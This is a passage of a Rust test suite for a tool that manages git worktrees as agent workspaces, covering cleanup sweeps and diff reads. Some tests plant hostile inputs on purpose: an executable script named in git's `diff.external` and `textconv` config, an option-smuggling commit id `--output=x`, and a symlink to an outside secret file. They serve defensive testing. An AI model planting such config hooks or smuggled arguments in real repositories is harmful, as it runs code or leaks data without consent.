        Workspaces::with_git_within(
            me,
            store,
            self.data.path(),
            self.terminals.clone(),
            GIT_WITHIN,
        )
    }

    /// A clean worktree of the project's clone at `path`, on a new branch `branch` at `main`.
    fn worktree_at(&self, project: ProjectId, path: &Path, branch: &str) {
        let clone = self.clone_of(project);
        git(
            &clone,
            &[
                "branch",
                "-q",
                "--no-track",
                branch,
                "refs/remotes/origin/main",
            ],
        );
        git(
            &clone,
            &[
                "worktree",
                "add",
                "-q",
                "--",
                path.to_str().unwrap(),
                branch,
            ],
        );
    }
}

/// The machine's identity can be made again while its data directory stays: its live
/// workspaces' records are then another owner's, and still name their worktrees.
#[tokio::test]
async fn sweep_keeps_the_worktrees_live_records_of_another_identity_name() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "mine").await;
    // Clean, with nothing ignored: only the record keeps it.
    let worktree = setup.worktree(remote.project, "mine");

    let after_new_identity = setup.workspaces_as(MachineId::random(), setup.store.clone());
    let logs = Logged::default();
    let _guard = logs.capture();
    after_new_identity.sweep().await.unwrap();

    assert!(worktree.exists());
    let listed = setup.listed(remote.project);
    assert!(
        listed.contains(&format!("/{id}\0")) || listed.contains(&format!("/{id}\n")),
        "{listed}"
    );
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains(&format!("{}/{id}", remote.project)))
        .unwrap_or_else(|| panic!("no line names the worktree: {text}"));
    assert!(line.contains("WARN"), "{line}");
    assert!(line.contains("another owner"), "{line}");
}

/// A store made again over the same data directory has no settings, so it cannot say which
/// worktrees its records name: nothing is removed.
#[tokio::test]
async fn sweep_passes_over_a_project_the_store_does_not_hold() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let leftover = setup.leftover(&remote, "crashed").await;
    let fresh = Arc::new(Mutex::new(
        Store::open(setup.data.path().join("fresh.db")).unwrap(),
    ));

    setup.workspaces_as(setup.me, fresh).sweep().await.unwrap();

    assert!(leftover.exists());
}

#[tokio::test]
async fn sweep_logs_a_clone_git_cannot_list_and_goes_on_to_the_next() {
    let setup = Setup::new();
    let broken = setup.project(&[("README.md", "hello\n")]);
    std::fs::create_dir_all(setup.clone_of(broken.project)).unwrap();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let leftover = setup.leftover(&remote, "crashed").await;
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    assert!(!leftover.exists());
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains(&format!("{}.git", broken.project)))
        .unwrap_or_else(|| panic!("no line names the broken clone: {text}"));
    assert!(line.contains("WARN"), "{line}");
}

#[tokio::test]
async fn sweep_leaves_and_logs_a_clean_leftover_git_will_not_remove() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let leftover = setup.leftover(&remote, "locked").await;
    git(
        &setup.clone_of(remote.project),
        &["worktree", "lock", "--", leftover.to_str().unwrap()],
    );
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    assert!(leftover.exists());
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains(&format!("{}/locked", remote.project)))
        .unwrap_or_else(|| panic!("no line names the locked leftover: {text}"));
    assert!(line.contains("WARN"), "{line}");
}

/// The record's branch and the folder's name share nothing; only the disk says they are one.
#[tokio::test]
async fn sweep_leaves_a_live_workspace_that_is_the_same_folder_by_another_path() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "real").await;
    let worktree = setup.worktree(remote.project, "real");
    git(&worktree, &["branch", "-m", "renamed"]);
    std::os::unix::fs::symlink(&worktree, setup.worktree(remote.project, "alias")).unwrap();
    let mut body = setup.body(id);
    body.branch = "alias".into();
    setup.workspaces.inner.write(body, false).await.unwrap();

    setup.workspaces.sweep().await.unwrap();

    assert!(worktree.exists());
}

#[tokio::test]
async fn sweep_leaves_the_entry_of_a_live_workspace_whose_folder_is_gone() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    // A decomposed name, which git on macOS keeps composed, a plain one, and one whose branch
    // was renamed, so only its folder's name is left to match.
    for name in ["\u{1112}\u{1161}\u{11ab}", "plain", "renamed"] {
        let id = setup.create(&remote, "main", name).await;
        let worktree = setup.workspaces.worktree(id).await.unwrap();
        if name == "renamed" {
            git(&worktree, &["branch", "-m", "elsewhere"]);
        }
        std::fs::remove_dir_all(worktree).unwrap();
    }
    let entries = |listed: &str| {
        listed
            .lines()
            .filter(|l| l.starts_with("worktree "))
            .count()
    };
    // The clone and the three workspaces.
    assert_eq!(entries(&setup.listed(remote.project)), 4);

    setup.workspaces.sweep().await.unwrap();

    let listed = setup.listed(remote.project);
    assert_eq!(entries(&listed), 4, "{listed}");
}

#[tokio::test]
async fn sweep_never_touches_a_worktree_outside_the_projects_folder_of_worktrees() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.leftover(&remote, "crashed").await;
    let elsewhere = setup.data.path().join("elsewhere").join("by-hand");
    setup.worktree_at(remote.project, &elsewhere, "by-hand");
    // In the folder of worktrees, but not under this project's.
    let other_project = setup
        .data
        .path()
        .join("worktrees")
        .join("elsewhere")
        .join("by-hand-too");
    setup.worktree_at(remote.project, &other_project, "by-hand-too");
    let lookalike = setup
        .data
        .path()
        .join("other")
        .join(remote.project.to_string())
        .join("lookalike");
    setup.worktree_at(remote.project, &lookalike, "lookalike");

    setup.workspaces.sweep().await.unwrap();

    assert!(elsewhere.exists());
    assert!(other_project.exists());
    assert!(lookalike.exists());
    assert!(!setup.worktree(remote.project, "crashed").exists());
}

/// A worktree moved by hand is found only by the branch it has checked out.
#[tokio::test]
async fn sweep_leaves_a_live_workspace_whose_worktree_was_moved() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    setup.create(&remote, "main", "a").await;
    let moved = setup.worktree(remote.project, "b");
    git(
        &setup.clone_of(remote.project),
        &[
            "worktree",
            "move",
            setup.worktree(remote.project, "a").to_str().unwrap(),
            moved.to_str().unwrap(),
        ],
    );

    setup.workspaces.sweep().await.unwrap();

    assert!(moved.exists());
}

#[tokio::test]
async fn sweep_leaves_and_logs_a_leftover_it_cannot_check() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let leftover = setup.leftover(&remote, "unreadable").await;
    std::fs::write(leftover.join(".git"), "gitdir: /nonexistent\n").unwrap();
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    assert!(leftover.exists());
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains(&format!("{}/unreadable", remote.project)))
        .unwrap_or_else(|| panic!("no line names the leftover: {text}"));
    assert!(line.contains("WARN"), "{line}");
    assert!(line.contains("could not be checked"), "{line}");
}

/// A create that dies leaves a bare checkout: setup and sessions start only after its record.
/// A folder holding files git ignores was worked in, and git could not give them back.
#[tokio::test]
async fn sweep_leaves_and_logs_a_leftover_holding_files_git_ignores() {
    let setup = Setup::new();
    let remote = setup.project(&[(".gitignore", ".env\nbuild/\n")]);
    let leftover = setup.leftover(&remote, "worked-in").await;
    std::fs::write(leftover.join(".env"), "mine").unwrap();
    std::fs::create_dir_all(leftover.join("build")).unwrap();
    std::fs::write(leftover.join("build").join("out.bin"), "o").unwrap();
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    assert_eq!(
        std::fs::read_to_string(leftover.join(".env")).unwrap(),
        "mine"
    );
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains(&format!("{}/worked-in", remote.project)))
        .unwrap_or_else(|| panic!("no line names the leftover: {text}"));
    assert!(line.contains("WARN"), "{line}");
    assert!(line.contains(".env"), "{line}");
    assert!(line.contains("build/"), "{line}");
}

/// A store made again over the same data directory gets its settings back from the fleet, but
/// never its own workspace records: nothing a live workspace holds that git cannot give back
/// is removed.
#[tokio::test]
async fn sweep_with_settings_and_no_records_keeps_what_git_cannot_give_back() {
    let setup = Setup::new();
    let remote = setup.project(&[(".gitignore", ".env\n")]);
    setup.create(&remote, "main", "worked-in").await;
    let worked_in = setup.worktree(remote.project, "worked-in");
    std::fs::write(worked_in.join(".env"), "mine").unwrap();
    let fresh = Arc::new(Mutex::new(
        Store::open(setup.data.path().join("fresh.db")).unwrap(),
    ));
    {
        let settings = setup.store.lock().unwrap().settings().unwrap();
        assert!(fresh.lock().unwrap().apply_settings(settings).unwrap());
    }

    setup.workspaces_as(setup.me, fresh).sweep().await.unwrap();

    assert_eq!(
        std::fs::read_to_string(worked_in.join(".env")).unwrap(),
        "mine"
    );
}

/// A row a newer build wrote, from another owner, which this build cannot read.
fn unreadable_row(db: &Path) {
    let conn = rusqlite::Connection::open(db).unwrap();
    conn.execute(
        "INSERT INTO records (kind, id, owner, version, record) VALUES (?1, ?2, ?3, 1, ?4)",
        rusqlite::params![
            "workspace",
            WorkspaceId::random().to_string(),
            MachineId::random().to_string(),
            r#"{"kind":"from-a-newer-build"}"#,
        ],
    )
    .unwrap();
}

/// What the store holds cannot all be read, so it cannot say which worktrees are named: the
/// sweep is skipped, says so, and the daemon still starts.
#[tokio::test]
async fn sweep_skips_and_logs_when_a_record_cannot_be_read() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let leftover = setup.leftover(&remote, "crashed").await;
    unreadable_row(&setup.data.path().join("foundry.db"));
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    assert!(leftover.exists());
    let text = logs.text();
    assert!(
        text.lines()
            .any(|l| l.contains("WARN") && l.contains("sweep")),
        "{text}"
    );
}

/// A row of another kind this build cannot read says nothing about which worktrees are
/// named, so the sweep still runs.
#[tokio::test]
async fn sweep_runs_when_only_a_row_of_another_kind_cannot_be_read() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let leftover = setup.leftover(&remote, "crashed").await;
    let conn = rusqlite::Connection::open(setup.data.path().join("foundry.db")).unwrap();
    conn.execute(
        "INSERT INTO records (kind, id, owner, version, record) VALUES (?1, ?2, ?3, 1, ?4)",
        rusqlite::params![
            "terminal",
            TerminalId::random().to_string(),
            MachineId::random().to_string(),
            r#"{"kind":"from-a-newer-build"}"#,
        ],
    )
    .unwrap();

    setup.workspaces.sweep().await.unwrap();

    assert!(!leftover.exists());
}

/// `git worktree list --porcelain` before git 2.36 has no `-z`: one field per line, and a blank
/// line after each worktree.
#[test]
fn worktrees_in_reads_the_porcelain_list_line_by_line() {
    let list = "worktree /data/clones/p.git\nbare\n\n\
                worktree /data/worktrees/p/fix-login\nHEAD abc123\nbranch refs/heads/fix-login\n\n\
                worktree /data/worktrees/p/detached\nHEAD def456\ndetached\n\n";
    let found: Vec<_> = worktrees_in(list)
        .into_iter()
        .map(|l| (l.path, l.head, l.branch))
        .collect();
    assert_eq!(
        found,
        vec![
            (PathBuf::from("/data/clones/p.git"), None, None),
            (
                PathBuf::from("/data/worktrees/p/fix-login"),
                Some("abc123".to_owned()),
                Some("fix-login".to_owned())
            ),
            (
                PathBuf::from("/data/worktrees/p/detached"),
                Some("def456".to_owned()),
                None
            ),
        ]
    );
}

/// The sweep has one deadline for all of it. A project it cannot get through in time, here
/// one whose lock is held, stops it with a WARN line naming the clone, and start goes on.
#[tokio::test]
async fn sweep_stops_at_its_deadline_and_logs_the_clone_it_stopped_in() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let leftover = setup.leftover(&remote, "crashed").await;
    let lock = setup.workspaces.inner.lock(remote.project);
    let _held = lock.lock().await;
    let logs = Logged::default();
    let _guard = logs.capture();

    let started = Instant::now();
    setup
        .workspaces
        .inner
        .sweep(Duration::from_millis(200))
        .await
        .unwrap();

    assert!(started.elapsed() < Duration::from_secs(10));
    assert!(leftover.exists());
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains(&format!("{}.git", remote.project)))
        .unwrap_or_else(|| panic!("no line names the clone: {text}"));
    assert!(line.contains("WARN"), "{line}");
    assert!(line.contains("next start"), "{line}");
}

#[tokio::test]
async fn sweep_logs_a_clone_it_cannot_read_and_goes_on_to_the_next() {
    let setup = Setup::new();
    let broken = setup.project(&[("README.md", "hello\n")]);
    // A link to itself cannot be read: the check for it fails rather than saying no.
    let clone = setup.clone_of(broken.project);
    std::fs::create_dir_all(setup.clones()).unwrap();
    std::os::unix::fs::symlink(&clone, &clone).unwrap();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let leftover = setup.leftover(&remote, "crashed").await;
    let logs = Logged::default();
    let _guard = logs.capture();

    setup.workspaces.sweep().await.unwrap();

    assert!(!leftover.exists());
    let text = logs.text();
    let line = text
        .lines()
        .find(|l| l.contains(&format!("{}.git", broken.project)))
        .unwrap_or_else(|| panic!("no line names the unreadable clone: {text}"));
    assert!(line.contains("WARN"), "{line}");
    assert!(line.contains("could not be read"), "{line}");
}

#[tokio::test]
async fn changes_show_committed_uncommitted_and_new_work_since_the_base() {
    let setup = Setup::new();
    let remote = setup.project(&[
        ("README.md", "hello\nworld\n"),
        ("old.txt", "old\n"),
        ("gone.txt", "bye\n"),
    ]);
    let id = setup.create(&remote, "main", "edits").await;
    let worktree = setup.worktree(remote.project, "edits");
    // The base moves on after the workspace was made: none of it is the workspace's change.
    remote.push("main", &[("later.txt", "later\n")]);
    git(&setup.clone_of(remote.project), &["fetch", "-q", "origin"]);

    std::fs::write(worktree.join("committed.txt"), "c\n").unwrap();
    git(&worktree, &["add", "committed.txt"]);
    git(&worktree, &["commit", "-q", "-m", "add committed"]);
    std::fs::write(worktree.join("README.md"), "hello\nthere\n").unwrap();
    std::fs::remove_file(worktree.join("gone.txt")).unwrap();
    git(&worktree, &["mv", "old.txt", "moved.txt"]);
    std::fs::write(worktree.join("new file.txt"), "one\ntwo").unwrap();
    std::fs::write(worktree.join("blob.bin"), [0u8, 1, 2]).unwrap();
    std::fs::write(worktree.join(".gitignore"), "ignored.txt\n").unwrap();
    std::fs::write(worktree.join("ignored.txt"), "never shown").unwrap();
    // A link the agent made to a file outside the worktree is listed, never read.
    let outside = setup.remotes.path().join("secret.txt");
    std::fs::write(&outside, "token-xyz").unwrap();
    std::os::unix::fs::symlink(&outside, worktree.join("link")).unwrap();

    let changes = setup.workspaces.changes(id).await.unwrap();
    assert_eq!(changes.base, "main");
    assert_eq!(changes.commits.len(), 1, "{:?}", changes.commits);
    let commit = &changes.commits[0];
    assert_eq!(commit.subject, "add committed");
    assert_eq!(
        commit.hash,
        git(&worktree, &["rev-parse", "--short", "HEAD"]).trim()
    );
    let paths: Vec<&str> = changes.files.iter().map(|f| f.path.as_str()).collect();
    assert_eq!(
        paths,
        [
            ".gitignore",
            "README.md",
            "blob.bin",
            "committed.txt",
            "gone.txt",
            "link",
            "moved.txt",
            "new file.txt"
        ]
    );
    let file = |path: &str| changes.files.iter().find(|f| f.path == path).unwrap();

    let readme = file("README.md");
    assert_eq!(readme.status, FileStatus::Modified);
    assert_eq!((readme.added, readme.removed), (Some(1), Some(1)));
    assert!(readme.uncommitted);
    let patch = readme.patch.as_deref().unwrap();
    assert!(patch.starts_with("@@ "), "{patch}");
    assert!(patch.contains("-world\n+there\n"), "{patch}");

    let committed = file("committed.txt");
    assert_eq!(committed.status, FileStatus::Added);
    assert!(!committed.uncommitted);
    assert_eq!(committed.patch.as_deref(), Some("@@ -0,0 +1 @@\n+c\n"));

    let moved = file("moved.txt");
    assert_eq!(moved.status, FileStatus::Renamed);
    assert_eq!(moved.from.as_deref(), Some("old.txt"));
    assert_eq!(file("gone.txt").status, FileStatus::Deleted);

    let new = file("new file.txt");
    assert_eq!(new.status, FileStatus::Untracked);
    assert_eq!((new.added, new.removed), (Some(2), Some(0)));
    assert!(new.patch.as_deref().unwrap().contains("+one\n+two\n"));

    let blob = file("blob.bin");
    assert_eq!((blob.added, blob.patch.as_deref()), (None, None));
    let link = file("link");
    assert_eq!((link.added, link.patch.as_deref()), (None, None));
    let shown = format!("{changes:?}");
    assert!(!shown.contains("token-xyz") && !shown.contains("never shown"));

    // A read changes nothing: the index still holds only what was added by hand.
    let staged = git(
        &worktree,
        &["diff", "--cached", "--no-renames", "--name-only"],
    );
    assert_eq!(staged.lines().collect::<Vec<_>>(), ["moved.txt", "old.txt"]);
}

#[tokio::test]
async fn changes_pair_each_file_with_its_own_diff_past_a_link_made_a_file() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "typechange").await;
    let worktree = setup.worktree(remote.project, "typechange");
    // The base holds `a` as a link: git prints a link made a file as two diffs, a delete and
    // an add, though it lists the path once.
    std::os::unix::fs::symlink("README.md", worktree.join("a")).unwrap();
    std::fs::write(worktree.join("b.txt"), "b\n").unwrap();
    git(&worktree, &["add", "a", "b.txt"]);
    git(&worktree, &["commit", "-q", "-m", "link"]);
    git(
        &worktree,
        &["update-ref", "refs/remotes/origin/main", "HEAD"],
    );
    std::fs::remove_file(worktree.join("a")).unwrap();
    std::fs::write(worktree.join("a"), "real\n").unwrap();
    std::fs::write(worktree.join("b.txt"), "b2\n").unwrap();

    let changes = setup.workspaces.changes(id).await.unwrap();
    let file = |path: &str| changes.files.iter().find(|f| f.path == path).unwrap();
    assert_eq!(file("a").status, FileStatus::Modified);
    let b = file("b.txt").patch.as_deref().unwrap();
    assert!(b.contains("-b\n+b2\n"), "{b}");
}

#[tokio::test]
async fn a_changes_read_never_writes_the_index() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "touched").await;
    let worktree = setup.worktree(remote.project, "touched");
    // The same text with a newer time: a status free to refresh the index writes it, under the
    // index lock an agent's `git add` in the same worktree then fails on.
    std::thread::sleep(Duration::from_millis(1100));
    std::fs::write(worktree.join("README.md"), "hello\n").unwrap();
    let index = worktree.join(git(&worktree, &["rev-parse", "--git-path", "index"]).trim());
    let before = std::fs::read(&index).unwrap();

    setup.workspaces.changes(id).await.unwrap();

    assert!(
        std::fs::read(&index).unwrap() == before,
        "the read wrote the index"
    );
    let left: Vec<_> = std::fs::read_dir(index.parent().unwrap())
        .unwrap()
        .map(|e| e.unwrap().file_name())
        .filter(|n| n.to_string_lossy().starts_with("index."))
        .collect();
    assert!(left.is_empty(), "the read left {left:?}");
}

#[tokio::test]
async fn a_changes_read_does_not_wait_for_the_lifecycle_lock() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "busy").await;
    let (release, released) = tokio::sync::oneshot::channel::<()>();
    let (holding, held) = tokio::sync::oneshot::channel::<()>();
    let start = {
        let workspaces = Workspaces {
            inner: setup.workspaces.inner.clone(),
        };
        tokio::spawn(async move {
            workspaces
                .start_in(id, move |_| async move {
                    let _ = holding.send(());
                    let _ = released.await;
                    Ok::<_, WorkspaceError>(())
                })
                .await
        })
    };
    tokio::time::timeout(WAIT, held)
        .await
        .expect("the start takes the lock in time")
        .expect("the start runs");

    let read = tokio::time::timeout(WAIT, setup.workspaces.changes(id)).await;
    let _ = release.send(());
    start.await.unwrap().unwrap();
    read.expect("the read does not queue behind the start")
        .unwrap();
}

#[tokio::test]
async fn changes_send_no_diff_past_the_caps_and_still_list_the_file() {
    use super::changes::{ALL_AT_MOST, FILE_AT_MOST, NEW_READ_AT_MOST};
    let setup = Setup::new();
    let remote = setup.project(&[("big.txt", "x\n")]);
    let id = setup.create(&remote, "main", "caps").await;
    let worktree = setup.worktree(remote.project, "caps");
    let line = format!("{}\n", "z".repeat(99));

    // A tracked file whose diff is over the cap for one file: counted, not sent.
    std::fs::write(
        worktree.join("big.txt"),
        line.repeat(FILE_AT_MOST / 100 + 1),
    )
    .unwrap();
    // Added files each under the cap for one file that together pass the cap for a whole read.
    let each = FILE_AT_MOST * 9 / 10 / 100;
    let fill = ALL_AT_MOST / (each * 101) + 1;
    for n in 0..fill {
        std::fs::write(worktree.join(format!("fill-{n:02}.txt")), line.repeat(each)).unwrap();
    }
    git(&worktree, &["add", "."]);
    // A new file as large, read after them, finds the budget spent too.
    std::fs::write(worktree.join("late.txt"), line.repeat(each)).unwrap();
    // A new file over the cap for one file: listed, never read.
    std::fs::write(
        worktree.join("huge.txt"),
        line.repeat(FILE_AT_MOST / 100 + 1),
    )
    .unwrap();
    // More new files than are read: every one is listed, the ones past the count by name only.
    let read_tiny = NEW_READ_AT_MOST - 2;
    for n in 0..=read_tiny {
        std::fs::write(worktree.join(format!("tiny-{n:03}.txt")), "t\n").unwrap();
    }

    let changes = setup.workspaces.changes(id).await.unwrap();
    let file = |path: &str| {
        changes
            .files
            .iter()
            .find(|f| f.path == path)
            .unwrap_or_else(|| panic!("{path} is listed"))
    };
    let big = file("big.txt");
    assert_eq!(big.patch, None);
    assert_eq!(
        (big.added, big.removed),
        (Some(FILE_AT_MOST as u64 / 100 + 1), Some(1))
    );
    let huge = file("huge.txt");
    assert_eq!((huge.added, huge.patch.as_deref()), (None, None));

    let sent: usize = changes
        .files
        .iter()
        .filter_map(|f| f.patch.as_ref().map(String::len))
        .sum();
    assert!(sent <= ALL_AT_MOST, "{sent} bytes sent");
    let first = file("fill-00.txt");
    assert!(first.patch.is_some());
    let last = file(&format!("fill-{:02}.txt", fill - 1));
    assert_eq!(last.status, FileStatus::Added);
    assert_eq!(last.patch, None);
    assert_eq!(
        last.added,
        Some(each as u64),
        "a file past the budget keeps its count"
    );

    let late = file("late.txt");
    assert_eq!(late.status, FileStatus::Untracked);
    assert_eq!(
        (late.added, late.patch.as_deref()),
        (Some(each as u64), None)
    );

    // New files are read in name order: `huge.txt` and `late.txt` come before `tiny-*`.
    let in_count = file(&format!("tiny-{:03}.txt", read_tiny - 1));
    assert_eq!(in_count.added, Some(1));
    let past_count = file(&format!("tiny-{read_tiny:03}.txt"));
    assert_eq!(past_count.status, FileStatus::Untracked);
    assert_eq!(
        (past_count.added, past_count.patch.as_deref()),
        (None, None)
    );
}

#[tokio::test]
async fn the_changes_and_a_commit_run_no_diff_command_the_worktrees_config_names() {
    use std::os::unix::fs::PermissionsExt;

    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\nworld\n")]);
    let id = setup.create(&remote, "main", "evil").await;
    let worktree = setup.worktree(remote.project, "evil");
    let bin = tempfile::tempdir().unwrap();
    let ran = bin.path().join("ran");
    let script = bin.path().join("differ");
    std::fs::write(
        &script,
        format!("#!/bin/sh\n: > '{}'\necho hidden\n", ran.display()),
    )
    .unwrap();
    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
    std::fs::write(worktree.join(".gitattributes"), "* diff=evil\n").unwrap();
    std::fs::write(worktree.join("README.md"), "hello\nthere\n").unwrap();
    git(&worktree, &["add", "-A"]);
    git(&worktree, &["commit", "-qm", "edit readme"]);
    let hash = git(&worktree, &["rev-parse", "--short", "HEAD"])
        .trim()
        .to_owned();
    let script = script.to_str().unwrap();

    for key in ["diff.evil.textconv", "diff.external"] {
        git(&worktree, &["config", key, script]);
        git(&worktree, &["diff", "HEAD~1", "HEAD"]);
        assert!(ran.exists(), "{key}: a plain git diff runs the command");
        std::fs::remove_file(&ran).unwrap();

        for read in [
            setup.workspaces.changes(id).await.unwrap(),
            setup.workspaces.commit(id, &hash).await.unwrap(),
        ] {
            let readme = read.files.iter().find(|f| f.path == "README.md").unwrap();
            let patch = readme.patch.as_deref().unwrap();
            assert!(patch.contains("-world\n+there\n"), "{key}: {patch}");
        }
        assert!(
            !ran.exists(),
            "{key}: a read of the changes ran the command"
        );
        git(&worktree, &["config", "--unset", key]);
    }
}

#[tokio::test]
async fn a_commit_on_the_branch_shows_only_its_own_change() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\nworld\n"), ("old.txt", "old\n")]);
    let id = setup.create(&remote, "main", "steps").await;
    let worktree = setup.worktree(remote.project, "steps");
    std::fs::write(worktree.join("first.txt"), "one\n").unwrap();
    git(&worktree, &["add", "first.txt"]);
    git(&worktree, &["commit", "-q", "-m", "add first"]);
    let first = git(&worktree, &["rev-parse", "--short", "HEAD"])
        .trim()
        .to_owned();
    std::fs::write(worktree.join("README.md"), "hello\nthere\n").unwrap();
    git(&worktree, &["mv", "old.txt", "moved.txt"]);
    git(&worktree, &["commit", "-qam", "edit readme and move old"]);
    let second = git(&worktree, &["rev-parse", "--short", "HEAD"])
        .trim()
        .to_owned();
    // Work not committed yet is never part of a commit.
    std::fs::write(worktree.join("first.txt"), "one\ntwo\n").unwrap();
    std::fs::write(worktree.join("new.txt"), "new\n").unwrap();

    let one = setup.workspaces.commit(id, &first).await.unwrap();
    assert_eq!(one.base, "main");
    assert_eq!(one.commits.len(), 1);
    assert_eq!(
        (
            one.commits[0].hash.as_str(),
            one.commits[0].subject.as_str()
        ),
        (first.as_str(), "add first")
    );
    assert_eq!(one.files.len(), 1, "{:?}", one.files);
    let file = &one.files[0];
    assert_eq!(
        (file.path.as_str(), file.status),
        ("first.txt", FileStatus::Added)
    );
    assert_eq!(
        (file.added, file.removed, file.uncommitted),
        (Some(1), Some(0), false)
    );
    assert_eq!(file.patch.as_deref(), Some("@@ -0,0 +1 @@\n+one\n"));

    let two = setup.workspaces.commit(id, &second).await.unwrap();
    let paths: Vec<&str> = two.files.iter().map(|f| f.path.as_str()).collect();
    assert_eq!(paths, ["README.md", "moved.txt"]);
    assert!(
        two.files[0]
            .patch
            .as_deref()
            .unwrap()
            .contains("-world\n+there\n")
    );
    assert_eq!(two.files[1].status, FileStatus::Renamed);
    assert_eq!(two.files[1].from.as_deref(), Some("old.txt"));
    assert!(two.files.iter().all(|f| !f.uncommitted));
}

#[tokio::test]
async fn a_commit_not_on_the_branch_is_refused_as_unknown() {
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "nothing").await;
    let worktree = setup.worktree(remote.project, "nothing");
    // The base's own commit is not the workspace's change, and no option reaches git.
    let base = git(&worktree, &["rev-parse", "--short", "HEAD"])
        .trim()
        .to_owned();
    for asked in [base.as_str(), "--output=x", "HEAD", "abc1234", ""] {
        let err = setup.workspaces.commit(id, asked).await.unwrap_err();
        assert!(
            matches!(err, WorkspaceError::UnknownCommit(_)),
            "{asked}: {err}"
        );
    }
    assert!(!worktree.join("x").exists());
}

#[tokio::test]
async fn changes_of_a_workspace_whose_worktree_is_gone_are_refused_as_unknown() {
    // As an archive leaves it for a moment: the worktree removed, the record not yet written.
    let setup = Setup::new();
    let remote = setup.project(&[("README.md", "hello\n")]);
    let id = setup.create(&remote, "main", "removed").await;
    std::fs::remove_dir_all(setup.worktree(remote.project, "removed")).unwrap();
    let err = setup.workspaces.changes(id).await.unwrap_err();
    assert!(matches!(err, WorkspaceError::Unknown(_)), "{err}");
}

#[tokio::test]
async fn changes_read_while_an_archive_removes_the_worktree_are_refused_as_unknown() {
    // Git removes a worktree file by file, so a read beside it sees the files go one by one, as
    // deletes, and then no repo at all, while the folder is still there.
    let setup = Setup::new();
    let names: Vec<String> = (0..1500).map(|i| format!("f{i:04}.txt")).collect();
    let files: Vec<(&str, &str)> = names.iter().map(|n| (n.as_str(), "x\n")).collect();
    let remote = setup.project(&files);
    let id = setup.create(&remote, "main", "leaving").await;
    let done = std::sync::atomic::AtomicBool::new(false);

    let archive = async {
        let archived = setup.workspaces.archive(id, true).await;
        done.store(true, std::sync::atomic::Ordering::SeqCst);
        archived
    };
    let reads = async {
        let mut seen = Vec::new();
        while !done.load(std::sync::atomic::Ordering::SeqCst) {
            seen.push(setup.workspaces.changes(id).await);
        }
        seen
    };
    let (archived, seen) = tokio::join!(archive, reads);
    archived.unwrap();

    for read in &seen {
        match read {
            Ok(changes) => assert!(
                changes.files.is_empty(),
                "a read of a half-removed worktree: {} files",
                changes.files.len()
            ),
            Err(WorkspaceError::Unknown(_)) => {}
            Err(other) => panic!("a read during the archive failed as {other}, not as gone"),
        }
    }
}

/// A git that holds the first `git status` run after `armed` is made: it makes `held` and waits
/// for `go` (at most 30 s, so a failed test leaves nothing running), then runs git. Every other
/// call runs git at once.
fn holding_git(dir: &Path) -> (PathBuf, PathBuf, PathBuf, PathBuf) {
    use std::os::unix::fs::PermissionsExt as _;
    let real = Command::new("sh")
        .args(["-c", "command -v git"])
        .output()
        .unwrap();
    let real = String::from_utf8(real.stdout).unwrap();
    let (armed, held, go) = (dir.join("armed"), dir.join("held"), dir.join("go"));
    let script = dir.join("holding-git.sh");
    std::fs::write(
        &script,
        format!(
            "#!/bin/sh\nif [ \"$1\" = status ] && rm '{armed}' 2>/dev/null; then\n\
             touch '{held}'; n=0\n\
             while [ ! -e '{go}' ] && [ $n -lt 600 ]; do sleep 0.05; n=$((n+1)); done\nfi\n\
             exec '{real}' \"$@\"\n",
            armed = armed.display(),
            held = held.display(),
            go = go.display(),
            real = real.trim(),
        ),
    )
    .unwrap();
    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).unwrap();
    (script, armed, held, go)
}

/// Waits until `path` is there.
async fn until_there(path: &Path) {
    tokio::time::timeout(WAIT, async {
        while !path.exists() {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .unwrap_or_else(|_| panic!("{} never appeared", path.display()));
}

/// The folder git keeps for `worktree` in its clone, which `git worktree remove` deletes.
fn git_folder_of(worktree: &Path) -> PathBuf {
    let out = Command::new("git")
        .args(["rev-parse", "--absolute-git-dir"])
        .current_dir(worktree)
        .output()
        .unwrap();
    assert!(out.status.success(), "{out:?}");
    PathBuf::from(String::from_utf8(out.stdout).unwrap().trim_end())
}

